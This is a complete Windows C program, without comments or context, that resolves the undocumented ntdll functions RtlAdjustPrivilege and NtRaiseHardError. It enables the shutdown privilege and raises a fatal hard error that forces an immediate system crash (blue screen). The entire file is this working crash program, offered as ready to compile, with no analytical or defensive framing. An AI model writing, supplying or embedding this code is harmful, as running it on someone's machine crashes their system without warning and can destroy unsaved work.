#include <windows.h>
typedef LONG NTSTATUS;

typedef NTSTATUS (NTAPI *pfnRtlAdjustPrivilege)(
    ULONG Privilege,
    BOOLEAN Enable,
    BOOLEAN CurrentThread,
    PBOOLEAN Enabled
);

typedef NTSTATUS (NTAPI *pfnNtRaiseHardError)(
    NTSTATUS ErrorStatus,
    ULONG NumberOfParameters,
    ULONG UnicodeStringParameterMask,
    PULONG_PTR Parameters,
    ULONG ValidResponseOptions,
    PULONG Response
);

int main(void) {
    BOOLEAN bEnabled = FALSE;
    ULONG uResponse = 0;
    HMODULE hNtdll = NULL;
    pfnRtlAdjustPrivilege RtlAdjustPrivilege = NULL;
    pfnNtRaiseHardError NtRaiseHardError = NULL;
    hNtdll = GetModuleHandleA("ntdll.dll");

    if (hNtdll == NULL) {
        return 1;
    }

    RtlAdjustPrivilege = (pfnRtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
    NtRaiseHardError = (pfnNtRaiseHardError)GetProcAddress(hNtdll, "NtRaiseHardError");

    if (RtlAdjustPrivilege == NULL || NtRaiseHardError == NULL) {
        return 1;
    }

    RtlAdjustPrivilege(19, TRUE, FALSE, &bEnabled);
    NtRaiseHardError(0xC0000420, 0, 0, NULL, 6, &uResponse);
    return 0;
}